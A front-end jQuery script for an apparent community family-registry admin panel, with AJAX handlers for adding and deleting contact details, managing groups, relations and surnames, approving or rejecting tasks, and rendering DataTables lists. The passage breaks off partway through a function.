$(document).on("click", "#add_landline_new", function ()
{
  var landline_name = $('#txtLandlineName').val();
  var landline_no = $('#txtLandlineNo').val();

  if (landline_name == '' || landline_no == '')
    return;

  var pfc_id = $(this).attr("data-pfc-id");
  
  if (confirm('Are you sure you want to add landline details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'pfc_id': pfc_id,
              'landline_name': $('#txtLandlineName').val(),
              'landline_no': $('#txtLandlineNo').val()
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_tasks/add_landline",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#add_mobile_new", function ()
{
  var mobile_name = $('#ddlMobileName').val();
  var mobile_no = $('#txtMobileNo').val();
  var mobile_send_sms = $('#ddlMobileSendSms').val();
  var mobile_whatsapp = $('#ddlMobileWhatsapp').val();

  if (mobile_no == '')
    return;

  var pfc_id = $(this).attr("data-pfc-id");

  if (confirm('Are you sure you want to add mobile details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'pfc_id': pfc_id,
              'mobile_name': $('#ddlMobileName').val(),
              'mobile_no': $('#txtMobileNo').val(),
              'mobile_send_sms': $('#ddlMobileSendSms').val(),
              'mobile_whatsapp': $('#ddlMobileWhatsapp').val()
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_tasks/add_mobile",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#add_email_new", function ()
{
  var email_name = $('#txtEmailName').val();
  var email_address = $('#txtEmailAddress').val();
  var send_email = $('#ddlSendEmail').val();

  if (email_name == '' || email_address == '')
    return;

  var pfc_id = $(this).attr("data-pfc-id");

  if (confirm('Are you sure you want to add email details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'pfc_id': pfc_id,
              'email_name': $('#txtEmailName').val(),
              'email_address': $('#txtEmailAddress').val(),
              'send_email': $('#ddlSendEmail').val()
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_tasks/add_email",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#del_landline_new", function ()
{
  var id = $(this).attr("data-id");

  if (confirm('Are you sure you want to delete landline details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'id': id,
              'type': "landline"
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_tasks/delete_details",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#del_mobile_new", function ()
{
  var id = $(this).attr("data-id");

  if (confirm('Are you sure you want to delete mobile details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'id': id,
              'type': 'mobile'
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_tasks/delete_details",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#del_email_new", function ()
{
  var id = $(this).attr("data-id");

  if (confirm('Are you sure you want to delete email details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'id': id,
              'type': 'email'
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_tasks/delete_details",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#add_landline", function ()
{
  var landline_name = $('#txtLandlineName').val();
  var landline_no = $('#txtLandlineNo').val();

  if (landline_name == '' || landline_no == '')
    return;

  var pfc_no = $(this).attr("data-pfc");
  
  if (confirm('Are you sure you want to do request for adding landline details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'pfc_no': pfc_no,
              'landline_name': $('#txtLandlineName').val(),
              'landline_no': $('#txtLandlineNo').val()
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_family/add_landline",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      if (confirm("Do you want to submit your application or continue with other changes? Press OK to submit and cancel to continue with other changes."))
                      {
                        call_final_submit();
                      }
                      else
                      {
                        location.reload();
                      }
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                      window.location = SITE_URL + "unity_family/families";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#add_mobile", function ()
{
  var mobile_name = $('#ddlMobileName').val();
  var mobile_no = $('#txtMobileNo').val();
  var mobile_send_sms = $('#ddlMobileSendSms').val();
  var mobile_whatsapp = $('#ddlMobileWhatsapp').val();

  if (mobile_no == '')
    return;

  var pfc_no = $(this).attr("data-pfc");

  if (confirm('Are you sure you want to do request for adding mobile details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'pfc_no': pfc_no,
              'mobile_name': $('#ddlMobileName').val(),
              'mobile_no': $('#txtMobileNo').val(),
              'mobile_send_sms': $('#ddlMobileSendSms').val(),
              'mobile_whatsapp': $('#ddlMobileWhatsapp').val()
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_family/add_mobile",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      if (confirm("Do you want to submit your application or continue with other changes? Press OK to submit and cancel to continue with other changes."))
                      {
                        call_final_submit();
                      }
                      else
                      {
                        location.reload();
                      }
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                      window.location = SITE_URL + "unity_family/families";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#add_email", function ()
{
  var email_name = $('#txtEmailName').val();
  var email_address = $('#txtEmailAddress').val();
  var send_email = $('#ddlSendEmail').val();

  if (email_name == '' || email_address == '')
    return;

  var pfc_no = $(this).attr("data-pfc");

  if (confirm('Are you sure you want to do request for adding email details?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'pfc_no': pfc_no,
              'email_name': $('#txtEmailName').val(),
              'email_address': $('#txtEmailAddress').val(),
              'send_email': $('#ddlSendEmail').val()
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_family/add_email",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      if (confirm("Do you want to submit your application or continue with other changes? Press OK to submit and cancel to continue with other changes."))
                      {
                        call_final_submit();
                      }
                      else
                      {
                        location.reload();
                      }
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                      window.location = SITE_URL + "unity_family/families";
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

function final_submit()
{
  if (confirm('Are you sure you want to do final submit?'))
  {
    call_final_submit();
  }
}

function call_final_submit()
{
  var pfc_no = $('#pfc_no').val();

  $("#page_loader").addClass("show");
  $("#page_loader").removeClass("hide");

  var params =
          {
            'pfc_no': pfc_no
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "unity_family/final_submit",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                  $("#page_loader").addClass("hide");
                  $("#page_loader").removeClass("show");

                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    notify_user("success", "Success", response.message);
                    window.location = SITE_URL + "unity_family/families";
                  } 
                  else 
                  {
                    notify_user("error", "Error", response.message);
                  }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });  
}

function get_groups()
{
  var buttons;
  var params =
          {
          };
  console.log("params" + params);
  table = $('#dt_groups').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_family/lists_groups",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No groups available currently!"
            },
            order: [[0, "asc"]],
            columns: [

              {"data": "id", visible: false},
              {"data": "group_name",
                render: function (data, type, row) {
                  return row.id.padStart(2,'0') + row.group_name;
                }
              },
              {"data": "group_details"},
              {"data": "vatani"},
              {"data": "sampraday"},
              {"data": "gachchh"},
              {"data": "city"},
              {"data": "country"},
              {"data": "created_date"},
              {"data": "action",
                render: function (data, type, row) {
                  buttons = '<span class="btn default btn-xs bg-purple" id="edit_group" data-id="' + row.id + '" ><i class="fa fa-edit i_link" id="edit_group" title="Edit"></i>Edit</span>' +  ' ' +
                  '<span class="btn default btn-xs bg-red" id="delete_group" data-id="' + row.id + '" ><i class="fa fa-trash i_link" id="delete_group" title="Delete"></i>Delete</span>';
                  return buttons;
                }
              },
            ]
          });
}

$('#frm_group').on('submit', function (event)
{
  event.preventDefault();

  var group_name = $('#txtGroupName').val();
  var group_details = $('#txtGroupDetails').val();
  var vatani = $('#ddlVatani').val();
  var sampraday = $('#ddlSampraday').val();
  var gachchh = $('#ddlGachchh').val();
  var city = $('#txtCity').val();
  var country = $('#txtCountry').val();
  var txt_id = $('#txt_id').val();

  var formData = new FormData(this);

  formData.append("group_name", group_name);
  formData.append("group_details", group_details);
  formData.append("vatani", vatani);
  formData.append("sampraday", sampraday);
  formData.append("gachchh", gachchh);
  formData.append("city", city);
  formData.append("country", country);
  formData.append("id", txt_id);

  $.ajax(
          {
            method: 'POST',
            url: SITE_URL + "unity_family/manage_group",
            data: formData,
            processData: false,
            contentType: false,
            cache: false,
            dataType: 'json'
          })
          .done(function (response)
          {
            try
            {
              var status = response.status;
              var message = response.message;

              if (status == true)
              {
                notify_user("success", "Success", message);
                window.location = SITE_URL + "unity_family/groups";

              } else {
                notify_user("error", "Error", message);
              }
            } catch (e)
            {
              var message = "Exception while request. Please try again." + e;
              notify_user("error", "Error", message);
            }
          });
});

$(document).on("click", "#edit_group", function ()
{
  clear_data($('#frm_group'), 'Edit Group');
  var id = $(this).attr("data-id");

  var params =
          {
            'id': id
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "unity_family/edit_group",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                var res = response.data;
                $('#txt_id').val(id);
                $('#txtGroupName').val(res.group_name);
                $('#txtGroupDetails').val(res.group_details);
                $('#ddlVatani').val(res.vatani);
                $('#ddlSampraday').val(res.sampraday);
                $('#ddlGachchh').val(res.gachchh);
                $('#txtCity').val(res.city);
                $('#txtCountry').val(res.country);
                $('#add_new_group').modal({backdrop: 'static', keyboard: false});
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
});

$(document).on("click", "#delete_group", function ()
{
  if (confirm('Are you sure you want to delete group?'))
  {
    var id = $(this).attr("data-id");
    var params =
            {
              'id': id
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_family/delete_group",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    notify_user("success", "Success", response.message);
                    location.reload();
                  } else {
                    notify_user("error", "Error", response.message);
                  }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

function get_relations()
{
  var buttons;
  var params =
          {
          };
  console.log("params" + params);
  table = $('#dt_relations').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_family/lists_relations",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No relations available currently!"
            },
            order: [[0, "asc"]],
            columns: [

              {"data": "id", visible: false},
              {"data": "name"},
              {"data": "created_date"},
              {"data": "action",
                render: function (data, type, row) {
                  buttons = '<a class = "btn default btn-xs bg-purple" id="edit_relation" data-id="' + row.id + '" data-name="' + row.name + '"><i class="fa fa-edit i_link" title="Edit Relation">Edit</i></a>' + ' ' +
                  '<span class="btn default btn-xs bg-red" id="delete_relation" data-id="' + row.id + '" ><i class="fa fa-trash i_link" id="delete_relation" title="Delete"></i>Delete</span>';
                  return buttons;
                }
              },
            ]
          });
}

$(document).on("click", "#edit_relation", function ()
{
  var id = $(this).attr("data-id");
  var name = $(this).attr("data-name");

  $('#txtRelationId').val(id);
  $('#txtRelationName').val(name);
  
  $('#btn_add_relation').text("Update");
});

$(document).on("click", "#btn_add_relation", function ()
{
  var relation_id = $('#txtRelationId').val();
  var relation_name = $('#txtRelationName').val();

  if (relation_name != '')
  {
    var params =
            {
              'relation_id': relation_id,
              'relation_name': relation_name,
              'type': $('#btn_add_relation').text()
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_family/manage_relation",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }  
});

$(document).on("click", "#delete_relation", function ()
{
  if (confirm('Are you sure you want to delete relation?'))
  {
    var id = $(this).attr("data-id");
    var params =
            {
              'id': id
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_family/delete_relation",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    notify_user("success", "Success", response.message);
                    location.reload();
                  } else {
                    notify_user("error", "Error", response.message);
                  }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

function get_family_surnames()
{
  var buttons;
  var params =
          {
          };
  console.log("params" + params);
  table = $('#dt_family_surnames').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_family/lists_family_surnames",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No data available currently!"
            },
            order: [[0, "asc"]],
            columns: [

              {"data": "id", visible: false},
              {"data": "name"},
              {"data": "created_date"},
              {"data": "action",
                render: function (data, type, row) {
                  buttons = '<a class = "btn default btn-xs bg-purple" id="edit_fs" data-id="' + row.id + '" data-name="' + row.name + '"><i class="fa fa-edit i_link" title="Edit">Edit</i></a>' + ' ' +
                  '<span class="btn default btn-xs bg-red" id="delete_fs" data-id="' + row.id + '" ><i class="fa fa-trash i_link" title="Delete"></i>Delete</span>';
                  return buttons;
                }
              },
            ]
          });
}

$(document).on("click", "#edit_fs", function ()
{
  var id = $(this).attr("data-id");
  var name = $(this).attr("data-name");

  $('#txtFsId').val(id);
  $('#txtFsName').val(name);
  
  $('#btn_add_family_surname').text("Update");
});

$(document).on("click", "#btn_add_family_surname", function ()
{
  var fs_id = $('#txtFsId').val();
  var fs_name = $('#txtFsName').val();

  if (fs_name != '')
  {
    var params =
            {
              'fs_id': fs_id,
              'fs_name': fs_name,
              'type': $('#btn_add_family_surname').text()
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_family/manage_family_surname",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }  
});

$(document).on("click", "#delete_fs", function ()
{
  if (confirm('Are you sure you want to delete family surname?'))
  {
    var id = $(this).attr("data-id");
    var params =
            {
              'id': id
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_family/delete_family_surname",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    notify_user("success", "Success", response.message);
                    location.reload();
                  } else {
                    notify_user("error", "Error", response.message);
                  }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

function get_public_tasks()
{
  var ddlStatus = $('#ddlStatus').val();
  var buttons;
  var params =
          {
            'status': ddlStatus,
          };

  table = $('#dt_public_tasks').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_tasks/lists_public_tasks",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No Public Tasks available currently!"
            },
            order: [[0, "asc"]],
            columns: [

              {"data": "pfc_no"},
              {"data": "head_name"},
              {"data": "cdate",
                render: function (data, type, row) {
                  if (data != null)
                  {
                    var date = data.split("/");
                    var newDate = new Date(date[2], date[1], date[0]);

                    return '<span style="display: none;">' + newDate.getTime() + "</span>" + data;
                  }

                  return data;
                }
              },
              {"data": "udate",
                render: function (data, type, row) {
                  if (data != null)
                  {
                    var date = data.split("/");
                    var newDate = new Date(date[2], date[1], date[0]);

                    return '<span style="display: none;">' + newDate.getTime() + "</span>" + data;
                  }

                  return data;
                }
              },
              {"data": "view",
                render: function (data, type, row) {
                  buttons = '<a class = "btn default btn-xs bg-green" id="view_task" href="' + SITE_URL + "unity_tasks/view_task_details/" + row.pfc_no + '/' + ddlStatus + '/0" ><i class="fa fa-eye i_link" title="Task Details">View Task</i></a>';
                  return buttons;
                }
              },
              {"data": "view",
                render: function (data, type, row) {
                  buttons = '<a class = "btn default btn-xs bg-green" id="view_family" href="' + SITE_URL + "unity_tasks/view_family/" + row.pfc_no + '" ><i class="fa fa-eye i_link" title="Family Details">View</i></a>';
                  return buttons;
                }
              },
            ]
          });
}

function get_admin_tasks()
{
  var ddlStatus = $('#ddlStatus').val();
  var buttons;
  var params =
          {
            'status': ddlStatus,
          };

  table = $('#dt_admin_tasks').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_tasks/lists_admin_tasks",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No Admin Tasks available currently!"
            },
            order: [[0, "asc"]],
            columns: [

              {"data": "pfc_no"},
              {"data": "head_name"},
              {"data": "cdate",
                render: function (data, type, row) {
                  if (data != null)
                  {
                    var date = data.split("/");
                    var newDate = new Date(date[2], date[1], date[0]);

                    return '<span style="display: none;">' + newDate.getTime() + "</span>" + data;
                  }

                  return data;
                }
              },
              {"data": "udate",
                render: function (data, type, row) {
                  if (data != null)
                  {
                    var date = data.split("/");
                    var newDate = new Date(date[2], date[1], date[0]);

                    return '<span style="display: none;">' + newDate.getTime() + "</span>" + data;
                  }

                  return data;
                }
              },
              {"data": "view",
                render: function (data, type, row) {
                  buttons = '<a class = "btn default btn-xs bg-green" id="view_task" href="' + SITE_URL + "unity_tasks/view_task_details/" + row.pfc_no + '/' + ddlStatus + '/1" ><i class="fa fa-eye i_link" title="Task Details">View Task</i></a>';
                  return buttons;
                }
              },
              {"data": "view",
                render: function (data, type, row) {                  
                  if (row.relation == 'self')
                  {
                    buttons = '<a class = "btn default btn-xs bg-green" id="view_family" href="' + SITE_URL + "unity_tasks/view_family/" + row.pfc_no + '" ><i class="fa fa-eye i_link" title="Family Details">View</i></a>' + 
                    '<a class = "btn default btn-xs bg-green" id="view_family" href="' + SITE_URL + "unity_tasks/view_head/" + row.id + '/' + row.pfc_no + '" ><i class="fa fa-eye i_link" title="Family Details">View Head</i></a>';
                  }
                  else
                  {
                    buttons = '<a class = "btn default btn-xs bg-green" id="view_family" href="' + SITE_URL + "unity_tasks/view_family/" + row.pfc_no + '" ><i class="fa fa-eye i_link" title="Family Details">View</i></a>';                  
                  }
                  
                  return buttons;
                }
              },
            ]
          });
}

function approve_all(element)
{
  if (confirm('Are you sure you want to approve the task?'))
  {    
    var formData = new FormData();
    formData.append("status", 1);

    var arr_ids = [];
    $('.ids').each(function(){
      arr_ids.push(this.value);
    });

    formData.append("task_ids", arr_ids.toString());

    for(var i = 0; i < arr_ids.length; i++)
    {
      var value_name = "value_" + arr_ids[i];

      var type = $('#' + value_name).attr('type');
      if (type == 'file')
      {
        formData.append(value_name, $('#' + value_name)[0].files[0]);
      }
      else
      {
        formData.append(value_name, $('#' + value_name).val());
      }
    }

    var arr_ids = [];
    $('.l_ids').each(function(){
      arr_ids.push(this.value);
    });

    formData.append("l_ids", arr_ids.toString());

    for(var i = 0; i < arr_ids.length; i++)
    {
      var value_name = "l_name_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());

      var value_name = "l_no_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());
    }

    var arr_ids = [];
    $('.m_ids').each(function(){
      arr_ids.push(this.value);
    });

    formData.append("m_ids", arr_ids.toString());

    for(var i = 0; i < arr_ids.length; i++)
    {
      var value_name = "m_name_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());

      var value_name = "m_no_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());

      var value_name = "m_send_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());

      var value_name = "m_whatsapp_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());
    }

    var arr_ids = [];
    $('.e_ids').each(function(){
      arr_ids.push(this.value);
    });

    formData.append("e_ids", arr_ids.toString());

    for(var i = 0; i < arr_ids.length; i++)
    {
      var value_name = "e_name_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());

      var value_name = "e_address_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());

      var value_name = "e_send_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_tasks/change_status_all",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "unity_tasks";
                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
}

function reject_all(element) 
{
  if (confirm('Are you sure you want to reject the task?'))
  {    
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData();
    formData.append("status", 2);
    formData.append("reason", $('#ddlReason').val());

    var arr_ids = [];
    $('.ids').each(function(){
      arr_ids.push(this.value);
    });

    formData.append("task_ids", arr_ids);

    for(var i = 0; i < arr_ids.length; i++)
    {
      var value_name = "value_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());
    }

    var arr_ids = [];
    $('.l_ids').each(function(){
      arr_ids.push(this.value);
    });

    formData.append("l_ids", arr_ids);

    for(var i = 0; i < arr_ids.length; i++)
    {
      var value_name = "l_name_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());

      var value_name = "l_no_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());
    }

    var arr_ids = [];
    $('.m_ids').each(function(){
      arr_ids.push(this.value);
    });

    formData.append("m_ids", arr_ids);

    for(var i = 0; i < arr_ids.length; i++)
    {
      var value_name = "m_name_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());

      var value_name = "m_no_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());

      var value_name = "m_send_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());

      var value_name = "m_whatsapp_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());
    }

    var arr_ids = [];
    $('.e_ids').each(function(){
      arr_ids.push(this.value);
    });

    formData.append("e_ids", arr_ids);

    for(var i = 0; i < arr_ids.length; i++)
    {
      var value_name = "e_name_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());

      var value_name = "e_address_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());

      var value_name = "e_send_" + arr_ids[i];
      formData.append(value_name, $('#' + value_name).val());
    }

    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_tasks/change_status_all",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "unity_tasks";
                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
}

function get_new_family()
{
  var ddlStatus = $('#ddlStatus').val();
  var buttons;
  var params =
          {
            'status': ddlStatus,
          };

  table = $('#dt_new_family').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_tasks/lists_new_family",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No New Family available currently!"
            },
            order: [[0, "asc"]],
            columns: [

              {"data": "id", visible: false},
              {"data": "pfc_no"},
              {"data": "first_name"},
              {"data": "middle_name"},
              {"data": "family_surname"},
              {"data": "postal_surname"},
              {"data": "vatani"},
              {"data": "sampraday"},
              {"data": "gachchh"},
              {"data": "city"},
              {"data": "country"},
              {"data": "status"},
              {"data": "cdate",
                render: function (data, type, row) {
                  if (data != null)
                  {
                    var date = data.split("/");
                    var newDate = new Date(date[2], date[1], date[0]);

                    return '<span style="display: none;">' + newDate.getTime() + "</span>" + data;
                  }

                  return data;
                }
              },
              {"data": "udate",
                render: function (data, type, row) {
                  if (data != null)
                  {
                    var date = data.split("/");
                    var newDate = new Date(date[2], date[1], date[0]);

                    return '<span style="display: none;">' + newDate.getTime() + "</span>" + data;
                  }

                  return data;
                }
              },
              {"data": "Action",
                render: function (data, type, row) {
                  buttons = '';
                  if (row.actual_status == 0)
                  {
                      buttons = '<a class = "btn default btn-xs bg-green" id="approve" data-type="family" data-id="' + row.id + '" >Approve</a>' + '<br/>' +
                            '<a class = "btn default btn-xs bg-red" id="reject" data-type="family" data-id="' + row.id + '" >Reject</a>';
                  }
                  
                  return buttons;
                }
              },
              {"data": "view",
                render: function (data, type, row) {
                  buttons = '';
                  if (row.actual_status == 0)
                  {
                    buttons = '<a class = "btn default btn-xs bg-purple" id="edit_family" href="' + SITE_URL + "unity_tasks/edit_new_family/" + row.id + '" ><i class="fa fa-edit i_link" title="Family Details">Edit</i></a>';
                  }

                  return buttons;
                }
              },
            ]
          });
}

function get_new_members()
{
  var ddlStatus = $('#ddlStatus').val();
  var buttons;
  var params =
          {
            'status': ddlStatus,
          };

